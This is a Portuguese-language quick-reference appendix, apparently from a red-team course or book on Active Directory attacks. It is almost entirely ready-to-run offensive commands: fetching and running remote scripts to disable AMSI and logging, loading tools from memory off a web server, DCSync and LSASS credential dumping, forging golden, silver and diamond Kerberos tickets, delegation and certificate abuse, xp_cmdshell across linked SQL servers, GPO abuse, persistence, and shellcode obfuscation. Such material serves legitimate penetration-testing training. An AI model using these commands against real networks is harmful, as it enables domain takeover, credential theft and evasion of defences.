# Referência de comandos

Aqui estão os comandos, agrupados pelo que você quer fazer. Cada um aparece também no capítulo que explica a técnica; esta é a versão para consulta rápida. Os binários costumam ser lançados por um carregador em memória (capítulo [12](../as-defesas/operando-sob-defesa.md)); abaixo aparece só a parte da ferramenta.

## Índice de ferramentas

Cada ferramenta é apresentada no capítulo em que aparece pela primeira vez. A última coluna diz em quais capítulos há comandos ou explicações dela.

| Ferramenta | O que é | Capítulos |
|---|---|---|
| **InvisiShell** | Abre um PowerShell sem os registros de script (script block, módulo e transcrição), usando um profiler do .NET | 12 |
| **NetLoader** | Carregador: baixa um binário .NET e o executa da memória, sem gravá-lo no disco | 12 |
| **Módulo ActiveDirectory** | Cmdlets oficiais da Microsoft para consultar e alterar o diretório, por ADWS | 1, 2, 3, 7, 8, 9, 10, 12, 13, 15, 16, 17, 18 |
| **PowerView** | Script PowerShell de enumeração e alteração do AD, por LDAP | 1, 2, 3, 5, 6, 7, 8, 9, 13, 14, 16, 17, 18 |
| **SharpADWS** | Binário .NET que enumera permissões e direitos de replicação por ADWS | 3, 7, 12, 13, 16, 18 |
| **SOAPHound** | Coletor para o BloodHound que usa ADWS em vez de LDAP | 13 |
| **SharpHound / BloodHound** | Coletor e visualizador de caminhos de ataque em forma de grafo | 3, 13 |
| **Rubeus** | Tudo o que envolve Kerberos: pedir, extrair, injetar e forjar tickets | 4, 5, 6, 7, 8, 12, 14, 15, 16, 17, 18 |
| **Mimikatz** | Extração de credenciais da memória e do diretório (LSASS, LSA Secrets, DCSync, trusts) | 4, 6, 10, 11, 12, 15, 17, 18 |
| **PPLBlade + pypykatz** | Gera um dump do LSASS, mesmo protegido, para analisar fora da máquina | 15 |
| **SharpDPAPI** | Decifra segredos protegidos por DPAPI (credenciais, cofres, certificados, chave de backup) | 8, 12, 15, 17, 18 |
| **Seatbelt** | Levantamento de configurações e segredos de uma máquina | 15 |
| **DSInternals** | Módulo PowerShell que replica contas (DCSync) e decodifica senhas gerenciadas | 7, 10, 15, 16, 17, 18 |
| **Certify** | Enumera e pede certificados no AD CS (Windows) | 8 |
| **Certipy** | O mesmo, em Python, com autenticação por certificado | 5, 8, 13, 18 |
| **keycred** | Grava e usa Shadow Credentials (chave pública na conta) | 5, 7, 8, 16, 18 |
| **SharpSuccessor** | Cria a dMSA e os vínculos do BadSuccessor | 7, 16 |
| **Powermad** | Cria contas de computador com a cota do usuário comum | 6, 16, 17 |
| **MS-RPRN** | Força uma máquina a se autenticar em outra (coerção) | 6 |
| **SharpGPOAbuse** | Altera uma GPO que você pode editar para executar comandos nas máquinas | 16 |
| **PowerUpSQL** | Enumera servidores SQL e percorre as ligações entre eles | 9, 13, 17 |
| **PowerUp / PrivescCheck / winPEAS** | Procuram caminhos de escalação de privilégio local | 14 |
| **LeakedHandlesFinder** | Acha handles privilegiados herdados por processos comuns | 14 |
| **Find-PSRemotingLocalAdminAccess** | Testa em quais máquinas a identidade atual é administradora | 14 |
| **winrs / PowerShell Remoting** | Execução remota por WinRM | 4, 6, 7, 11, 12, 14, 16, 17, 18 |
| **WSMan-WinRM / DCOMRunAs** | Execução remota sem `winrs`, e execução na sessão de outro usuário | 14 |
| **Invoke-EDRChecker** | Identifica produtos de defesa instalados em uma máquina | 11 |
| **Codecepticon / ConfuserEx** | Ofuscadores de código e de binários .NET | 12 |
| **DefenderCheck / AmsiTrigger** | Localizam o trecho exato que o antivírus ou o AMSI reconhecem | 12 |
| **Donut** | Converte um executável em shellcode | 12 |
| **Script de extração do Entra Connect / AADInternals** | Extraem e usam as credenciais do servidor de sincronização com a nuvem | 10 |

## Preparar a sessão e lançar ferramentas

```powershell
# PowerShell sem registros: prompt comum / prompt elevado. Saia sempre com "exit"
RunWithRegistryNonAdmin.bat
RunWithPathAsAdmin.bat
# desligar o log de script block e o AMSI de dentro de uma sessão
iex (iwr -UseBasicParsing http://<seu servidor>/sblog.txt)
# o conteúdo do amsi.txt pode ser gerado em https://amsi.fail (capítulo 12)
iex (iwr -UseBasicParsing http://<seu servidor>/amsi.txt)
# lançar um binário .NET da memória: do disco ou de um servidor web
NetLoader.exe --path <pasta>\Rubeus.exe --args <argumentos>
NetLoader.exe --path http://<servidor web>/Rubeus.exe --args triage
# levar o carregador ao alvo e fazer o download partir de 127.0.0.1
echo F | xcopy NetLoader.exe \\<alvo>\C$\Users\Public\NetLoader.exe /Y
winrs -r:<alvo> netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP da sua máquina>
C:\Users\Public\NetLoader.exe --path http://127.0.0.1:8080/<ferramenta.exe> --args <argumentos>
```

## Carregar as ferramentas de enumeração e coletar

```powershell
Import-Module .\ADModule\Microsoft.ActiveDirectory.Management.dll
Import-Module .\ADModule\ActiveDirectory\ActiveDirectory.psd1
. .\PowerView.ps1
SOAPHound.exe --buildcache --nolaps --cachefilename <arquivo.cache>
SOAPHound.exe --domain <domínio> --dc <DC> --bhdump --outputdirectory <pasta> --cachefilename <arquivo.cache> --nolaps
SharpHound.exe --collectionmethods Group,GPOLocalGroup,Session,Trusts,ACL,Container,ObjectProps,SPNTargets,CertServices --excludedcs
```

## Verificar as defesas de uma máquina

```powershell
$ExecutionContext.SessionState.LanguageMode
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
Invoke-EDRChecker -Remote -ComputerName <servidor>
```

## Rubeus: tickets

| Verbo | O que faz | Precisa de |
|---|---|---|
| `hash` | Calcula as chaves a partir da senha | Senha, usuário, domínio |
| `asktgt` | Pede um **TGT** | Chave, senha ou certificado da conta |
| `asktgs` | Pede um **service ticket** | Um TGT (arquivo, base64 ou `/luid`) |
| `ptt` | Injeta um ticket na sessão atual | Um ticket |
| `triage` | Lista os tickets de todas as sessões | Administrador local |
| `dump` | Extrai tickets da memória | Administrador local |
| `s4u` | Executa S4U2self e S4U2proxy | TGT de uma conta com delegação |
| `golden` | Fabrica um TGT | Chave do krbtgt |
| `silver` | Fabrica um service ticket, ou uma referência entre domínios | Chave do serviço ou do trust |
| `diamond` | Altera um TGT real | Chave do krbtgt + uma credencial |

```powershell
Rubeus.exe hash /user:<usuário> /password:<senha> /domain:<domínio>
Rubeus.exe asktgt /user:<usuário> /aes256:<chave> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
Rubeus.exe asktgs /service:<classe/host> /ticket:<TGT> /dc:<DC> /ptt
Rubeus.exe asktgs /service:<classe/host> /luid:<LUID> /nowrap
Rubeus.exe s4u /ticket:<TGT da conta com SPN> /msdsspn:"<classe/alvo>" /impersonateuser:<usuário> /altservice:http,host,cifs /ptt
Rubeus.exe golden /user:<usuário> /id:<RID> /domain:<domínio> /sid:<SID do domínio> /groups:513 /sids:<SID extra> /aes256:<chave do krbtgt> /ptt
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/<DOMÍNIO DE DESTINO> /aes256:<trust key> /sids:<SID extra> /nowrap
```

| Opção | Efeito |
|---|---|
| `/ptt` | Injeta o ticket obtido na sessão atual |
| `/nowrap` | Imprime o base64 em uma linha, para copiar |
| `/outfile:` | Grava o ticket em arquivo |
| `/opsec` | Faz o pedido parecer com o de um cliente Windows |
| `/createnetonly:... /show` | Cria um processo novo com identidade de rede e injeta nele. Exige prompt elevado |
| `/luid:` | Aponta para uma sessão de logon da máquina |
| `/dc:` e `/domain:` | A quem enviar o pedido. Essenciais entre domínios |
| `/ldap` | Busca no diretório os dados reais do usuário para montar o PAC |

## Roasting, delegação e coerção

```powershell
Rubeus.exe kerberoast /user:<conta> /simple /rc4opsec /outfile:<arquivo>
john.exe --wordlist=<lista> <arquivo>
Get-DomainUser -SPN
Get-DomainComputer -Unconstrained
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth
Rubeus.exe monitor /targetuser:<DC$> /interval:5 /nowrap
MS-RPRN.exe \\<DC a coagir> \\<servidor com delegação irrestrita>
Rubeus.exe s4u /user:<conta com delegação> /aes256:<chave> /impersonateuser:Administrator /msdsspn:<serviço da lista> /altservice:ldap /ptt
```

## Enumeração com o módulo oficial

```powershell
Get-ADPrincipalGroupMembership -Identity <usuário>
Get-ADComputer -Filter * -Properties 'msLAPS-PasswordExpirationTime'
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword
Get-ADTrust -Filter *
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"} -Server <domínio>
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' | select name,objectguid
Get-ADReplicationSite -Server <domínio> -Properties gpLink
Get-ADUser -Filter "samAccountName -like 'MSOL_*'" -Properties Description
```

## Enumeração de permissões

```powershell
SharpADWS.exe Cache
SharpADWS.exe Acl -user
SharpADWS.exe DCSync -action list
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match '<usuário ou grupo>'}
Get-DomainObjectAcl -Domain <outro domínio> -ResolveGUIDs | ?{$_.SecurityIdentifier -match '<seu SID>'}
Get-DomainGPOLocalGroup
```

## Alterar o diretório

```powershell
Add-ADGroupMember -Identity <grupo> -Members <usuário>
Set-ADComputer -Identity <alvo> -PrincipalsAllowedToDelegateToAccount <conta$>
Move-ADObject -Identity "<DN do objeto>" -TargetPath "<DN da OU de destino>"
Set-ADObject -Identity "<DN>" -Replace @{'<atributo>'='<valor>'}
Set-DomainObject -Identity "<objeto>" -Set @{'<atributo>'='<valor>'}
New-MachineAccount -Domain <domínio> -MachineAccount <nome> -Password $(ConvertTo-SecureString '<senha>' -AsPlainText -Force)
```

## Senhas gerenciadas

```powershell
Get-LapsADPassword -Identity <computador> -AsPlainText
$blob = (Get-ADServiceAccount -Identity <gMSA> -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
$pwd = ConvertFrom-ADManagedPasswordBlob $blob
ConvertTo-KerberosKey -Password $pwd.SecureCurrentPassword -Salt DOMINIO.MAIUSCULOhostnome.dominio.minusculo
```

## Credenciais

```powershell
Get-ADReplAccount -SamAccountName <conta> -Server <DC>
mimikatz.exe "lsadump::dcsync /user:<domínio\conta>" "exit"
mimikatz.exe "lsadump::dcsync /guid:{<GUID do objeto de trust>}" "exit"
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
PPLBlade.exe --mode dump --name lsass.exe --obfuscate
pypykatz.exe lsa minidump <arquivo>
SharpDPAPI.exe <módulo> {<GUID>}:<sha1 da chave mestra>
SharpDPAPI.exe certificates /pvk:<chave de backup>
SharpDPAPI.exe backupkey /nowrap
SharpDPAPI.exe machinecredentials
```

## Certificados e chaves públicas

```powershell
certipy find -u <usuário> -p <senha> -dc-ip <IP do DC> -stdout
certipy account -k -u <você@domínio> -user <alvo> -target <DC do alvo> read
certipy req -k -u <você@domínio> -ca <CA> -template <template> -upn <alvo@domínio> -sid <SID do alvo> -target <servidor da CA>
certipy auth -k -pfx <arquivo.pfx> -dc-ip <IP do DC do alvo>
keycred.exe add -u <DOMÍNIO/você> --aes-key <sua chave> -t <alvo> --dc <DC>
keycred.exe auth -u <DOMÍNIO/alvo> --pfx <arquivo.pfx> --dc <DC>
Certify.exe find /enrolleeSuppliesSubject
Certify.exe request /ca:<servidor\CA> /template:<template> /altname:<alvo>
Certify.exe request /ca:<servidor\CA> /template:<template de autenticação> /onbehalfof:<domínio\alvo> /enrollcert:<agente.pfx>
Rubeus.exe asktgt /user:<alvo> /certificate:<arquivo.pfx> /password:<senha do pfx> /ptt
```

No WSL, `export KRB5CCNAME=<arquivo.ccache>` aponta o ticket que as ferramentas Python devem usar. Em `find`, `account` e `req`, a opção `-k` manda autenticar com Kerberos; em `certipy auth`, ela faz o ticket obtido ser gravado também em formato `.kirbi`.

## Bancos de dados ligados

```powershell
Get-SQLInstanceDomain | Get-SQLServerInfo
Get-SQLServerLink -Instance <servidor>
Get-SQLServerLinkCrawl -Instance <servidor>
Get-SQLServerLinkCrawl -Instance <servidor> -Query 'exec master..xp_cmdshell ''<comando>''' -QueryTarget <nó>
```

## Movimentação e apoio

```powershell
winrs -r:<servidor> cmd
runas /user:<domínio\usuário> /netonly cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP da sua VM>
qwinsta /server:<servidor>
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags
klist
```

## Escalação local e acesso a máquinas

```powershell
Invoke-AllChecks
Invoke-PrivescCheck
winPEASx64.exe notcolor log
LeakedHandlesFinder.exe -a
Find-PSRemotingLocalAdminAccess -Domain <domínio> -Verbose
Enter-PSSession -ComputerName <servidor>
Invoke-Command -ScriptBlock {<comando>} -ComputerName (Get-Content <lista de servidores>)
Enter-PSSession <IP do servidor> -Authentication NegotiateWithImplicitCredential
```

## Tickets e memória de uma máquina

```powershell
Rubeus.exe triage
Rubeus.exe dump /luid:<LUID> /nowrap
Rubeus.exe ptt /ticket:<arquivo.kirbi ou base64>
klist purge
mimikatz.exe "sekurlsa::ekeys" "exit"
mimikatz.exe "token::elevate" "vault::cred /patch" "exit"
Seatbelt.exe keepass
```

## dMSA (BadSuccessor)

```powershell
SharpSuccessor.exe add /impersonate:<conta alvo> /path:"<DN da OU>" /account:<você> /name:<nome da dMSA>
Rubeus.exe asktgs /targetuser:<dMSA$> /service:krbtgt/<DOMÍNIO> /opsec /dmsa /nowrap /ptt /ticket:<seu TGT>
```

## GPO

```powershell
Get-DomainGPO
(Get-DomainOU -Identity <OU>).gplink
SharpGPOAbuse.exe --AddComputerTask --TaskName '<nome da tarefa>' --Author <DOMÍNIO\Administrator> --Command "cmd.exe" --Arguments "/c <comando>" --GPOName <nome da GPO>
```

## Travessia de trusts e persistência

```powershell
mimikatz.exe "lsadump::trust /patch" "exit"
Rubeus.exe golden /user:Administrator /id:500 /domain:<domínio filho> /sid:<SID do filho> /groups:513 /sids:<SID da raiz>-519 /aes256:<chave do krbtgt do filho> /ptt
Rubeus.exe diamond /krbkey:<chave do krbtgt> /user:<você> /password:<sua senha> /enctype:aes /ticketuser:<identidade a gravar> /domain:<domínio> /dc:<DC> /ticketuserid:<RID dela> /ptt
Add-DomainObjectAcl -TargetIdentity "<DN do domínio>" -PrincipalIdentity "<conta>" -Rights DCSync -Verbose
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f
```

## Identidade híbrida

```powershell
Get-ADUser -Filter "samAccountName -like 'MSOL_*'" -Properties Description
Get-ADSyncConnector
.\<script de extração>.ps1
```

## Ofuscação e empacotamento

```powershell
donut.exe -a 2 -f 1 -i <programa.exe> -b 1 -p "<argumentos do programa>"
injetor.exe <IP do servidor> <porta> <arquivo.bin>
rcedit-x64.exe <programa.exe> --set-version-string "ProductName" "<nome de produto>"
.\ByteToLineNumber.ps1 <script.ps1> <deslocamento em hexadecimal>
```
